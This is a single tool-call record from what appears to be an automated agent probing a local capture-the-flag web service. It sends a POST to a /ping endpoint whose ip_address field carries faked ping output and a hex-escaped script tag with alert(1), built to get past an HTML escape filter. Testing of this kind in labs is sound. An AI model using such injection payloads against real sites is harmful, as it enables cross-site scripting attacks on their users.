# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with unescaped content or flag if backslash sequences bypass HTML escape filter","directly_call_identifier":"test_regex_backslash_escape_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=127.0.0.1\n2 packets transmitted, 2 received, 0% packet loss\n\\x3c/h1\\x3e\\x3cscript\\x3ealert(1)\\x3c/script\\x3e\\x3ch1\\x3e","content-type":"application/x-www-form-urlencoded","method":"POST","regexp-match":"flag\\{|\u003cscript|alert\\(|onerror|\u003c/h1\u003e|\u0026#x","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"}}
```

